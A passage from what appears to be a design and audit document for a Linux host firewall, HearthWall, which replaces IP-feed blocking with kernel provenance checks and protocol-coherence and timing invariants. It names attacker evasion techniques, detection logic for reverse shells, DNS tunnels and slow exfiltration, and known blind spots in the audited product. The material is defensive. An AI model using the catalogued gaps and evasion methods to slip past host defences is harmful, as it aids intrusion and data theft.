| **Zero-Config Fire-and-Forget UX** | High (but inbound-only) | Low | Low (prompt fatigue) | Low (cluster ops) | Very Low | Medium (safe Balanced, manual Strict) | **Very High** (autonomous safe default + self-healing) |

---

## 3. Key Design Constraints for Standalone Linux (Zero Cloud / Zero Org Support)

### 3.1 Why Signature & IP-Feed Reliance Fundamentally Fails Against APTs

HearthAV 4.1's live firewall currently relies heavily on `@c2_4/6` and `@inbound4/6` IP feeds (capped at `MAX_LIVE_ELEMENTS = 16,384` in `hearth-netlink/src/lib.rs:28`) whenever the user is in the default `Balanced`, `Public`, or `Server` profiles. Against a capable adversary targeting a standalone Linux host, IP/domain/signature feeds fail by mathematical necessity:

1. **Ephemeral Infrastructure Churn (<24 Hours)**: Modern APTs and ransomware affiliates spin up single-victim VPS redirectors (DigitalOcean, Hetzner, Vultr, AWS Lightsail) or route through residential proxy meshes whose IPs have zero negative reputation at the time of intrusion and are discarded before any public threat feed ingests them.
2. **Compromised Legitimate Hosts & Living-off-Trusted-Sites (LOTS)**: Adversaries routinely stage C2 over legitimate SaaS APIs (GitHub Gists/Issues, Slack, Discord, Microsoft Graph, Google Drive, Telegram, AWS S3) or compromised benign servers. Blocking these IPs or domains causes catastrophic collateral breakage.
3. **CDN Shared Anycast & Domain Fronting / ECH**: A single Cloudflare, Fastly, Akamai, or CloudFront anycast IP serves tens of thousands of legitimate domains alongside attacker workers/frontends. IP-only LPM tries (`blocklist_v4/v6_outer`) cannot express domain/application discrimination, and HearthAV's own `carve()` + `MAX_LIVE_ELEMENTS = 16,384` proves IP-list scaling hits diminishing returns well before covering global attacker infrastructure.
4. **Zero-Day C2 & Standalone Isolation**: A standalone Linux workstation or server has **no enterprise SOC**, **no SIEM correlation across 10,000 peers**, **no commercial threat-intel firehose**, and **cannot deploy a corporate TLS MITM root CA** (which weakens transport security, breaks certificate pinning, and creates a massive local attack surface). Even if feeds exist, an offline or freshly targeted host must withstand zero-day C2 from packet zero.

### 3.2 Closing the Gap Locally via Mathematical, Stateful, Structural & Provenance Invariants

Because an adversary can freely rotate IPs, domains, TLS certificates, and binary hashes—**but cannot violate the physics of operating-system execution, network protocols, and information transfer**—HearthWall must replace feed-centric blocking with four locally verifiable invariant classes:

1. **Kernel Provenance & Object-Capability Invariants (Eliminating LOTL, Hijacking & FD-Passing)**
   * *Principle*: Network access is a capability bound to **cryptographic binary identity + intact lineage + untainted execution state**, never to an IP address or mutable process name alone.
   * *Local Realization*: Pin `(dev, ino, gen, sha256/fs-verity, package_owner)` at `execve`; propagate irreversible taint flags (`DOWNLOAD`, `MEMFD`, `INTERPRETER`, `INJECTED`, `CRED_READ`, `PTY_SHELL`) in kernel storage; bind creator provenance to every socket in `bpf_sk_storage` and re-validate on `lsm/file_receive` and every `lsm/socket_sendmsg` (including connected sockets and `uid < 1000` daemons); gate non-IP address families (`AF_PACKET`, `AF_VSOCK`, `AF_XDP`, `SOCK_RAW`) at `lsm/socket_create`.

2. **Structural & Zero-Decryption Protocol-Coherence Invariants (Eliminating Desync, QUIC, DoH & Spoofing)**
   * *Principle*: Legitimate protocols obey strict cross-layer causal consistency; evasion introduces detectable structural contradictions without ever decrypting application payloads.
   * *Local Realization*:
     * **L2–L4 Strictness**: XDP/TC pre-conntrack packet scrubbing (fragment overlap/tiny-frag drops, IPv6 ext-header caps, TCP flag/MSS/TTL sanity, IPv6 ND `hoplimit==255` & RA-guard).
     * **3-Way Zero-Decryption Coherence**: Enforce `(Observed TLS/QUIC-Initial SNI ∈ Recent Local DNS Cache for Dest IP)` AND `(Observed JA4/QUIC-JA4 ∈ Expected Fingerprint Class for Originating Binary)`. A `curl`/`python3`/unknown binary emitting a Chrome JA4, connecting to a raw IP with no prior DNS lookup, or sending an SNI mismatched against DNS immediately exposes C2/DoH/fronting locally with **zero feeds and zero TLS MITM**.

3. **Mathematical & Time-Series Physics Invariants (Eliminating Zero-Feed Beaconing, Slow Exfil, DNS Tunnels & Reverse Shells)**
   * *Principle*: Interactive shells, periodic C2 beacons, DNS tunnels, and covert exfiltration exhibit invariant statistical/information-theoretic signatures regardless of encryption or destination IP.
   * *Local Realization*:
     * **Beaconing**: Multi-hour (24–72h) per-`(binary, dest_cluster)` IAT spectral density (Lomb-Scargle / folded periodogram) + jitter-tolerant regularity + payload-size low-variance detection.
     * **Slow-and-Low Exfiltration**: Kernel bidirectional `bytes_out` / `bytes_in` tracking computing cumulative upload asymmetry (`bytes_out / (bytes_in + bytes_out)`) correlated with persistent credential/document access taint (never timing out after 10 minutes).
     * **Interactive Reverse-Shell Cadence**: Kernel `dup2`/PTY-to-socket linkage + encrypted turn-taking cadence (small inbound packet → sub-50ms bursty outbound reply on non-SSH/non-RDP sockets).
     * **DNS Tunneling**: Shannon entropy of subdomain labels, unique-subdomain cardinality per eTLD+1, query/response length ratios, and NXDOMAIN bursts.

4. **Tamper-Proof Self-Defense & Poison-Resistant Autonomous UX Invariants**
   * *Principle*: A standalone firewall fails if a user disables it out of frustration or if root malware silently shadows it with a higher-priority hook.
   * *Local Realization*: Remove blanket `uid == 0` exemption from `self.bpf.c`; gate all network BPF program types (`XDP`, `TC`, `NETFILTER`, `SOCK_OPS`); continuously attest all kernel netfilter hooks, TC qdiscs, and XDP attachments against split-view shadowing; seed per-binary capability envelopes automatically from signed OS package metadata so **99%+ of legitimate desktop/server workflows run zero-prompt**, while hard invariants and high-confidence behavioral violations enforce containment autonomously within a strict **<1.5% CPU / <64 MiB RAM / <25 µs latency** standalone budget.

---

### 3.3 Mapping Top 6 Architectural Gaps to HearthWall Research Pillars

| Priority Gap Identified in Audit | HearthAV 4.1 Evidence | HearthWall Research Pillar (`STATE.json`) |
|---|---|---|
| **Gap 1:** Non-IP Family (`AF_PACKET`/`VSOCK`/`XDP`), `SOCK_RAW`, `io_uring`, & L2/L3 Desync/DoS | `net_lsm.bpf.c:138`, `compile.rs:94-116, 233, 284-289` | **Pillar A** (`A_stateful_packet_antidesync`: H1, H2) + **Pillar B** |
| **Gap 2:** Connected-Socket & `SCM_RIGHTS` Post-Taint Exfiltration (`sk_verdict_storage` unread) | `net_lsm.bpf.c:171-181, 210-218`, `net_cgroup_fallback.bpf.c:14` | **Pillar B** (`B_process_lineage_identity`: H3, H4) |
| **Gap 3:** Unwired TLS/JA4, 0% QUIC/HTTP3, Host-Wide DoH/DoQ/DNS-Tunnel Blind Spot | `service.rs:1430-1436`, `tls.rs:7, 113`, `hearth-dns/src/lib.rs:34-196` | **Pillar C** (`C_zero_decryption_proto_coherence`: H5, H6) |
| **Gap 4:** Zero-Feed C2 Beaconing, Slow Exfil (`bytes_in` missing), & Reverse-Shell Cadence | `service.rs:354-383`, `net_lsm.bpf.c:217`, `graph.rs:23-27` | **Pillar D** (`D_standalone_apt_behavior_pivot`: H7, H8) |
| **Gap 5:** Binary-Blind Egress, `uid < 1000` Blind Spot, UX Cliff & Baseline Poisoning | `hearth-policy/src/lib.rs:48-55`, `apps.rs:44-80`, `sensor.bpf.c:11-16` | **Pillar E** (`E_fire_and_forget_autopolicy`: H9, H10) |
| **Gap 6:** `uid == 0` Self-Defense Exemption, Rogue XDP/TC/NF BPF, & Split-View `nftables` | `self.bpf.c:14-24, 32-55`, `runtime.rs:116-152, 235` | **Pillar F** (`F_unified_wargame_and_seams`: H11, H12) + **Pillar G** (H13, H14) |
